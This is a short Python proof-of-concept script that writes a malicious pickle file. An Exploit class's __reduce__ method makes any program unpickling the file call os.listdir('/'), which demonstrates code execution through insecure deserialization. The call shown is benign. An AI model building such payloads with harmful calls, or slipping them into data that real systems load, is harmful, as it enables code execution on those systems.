# payload1.py
import pickle, os


class Exploit:
    def __reduce__(self):
        return (os.listdir, ("/",))


with open("payload1.bin", "wb") as f:
    pickle.dump(Exploit(), f)
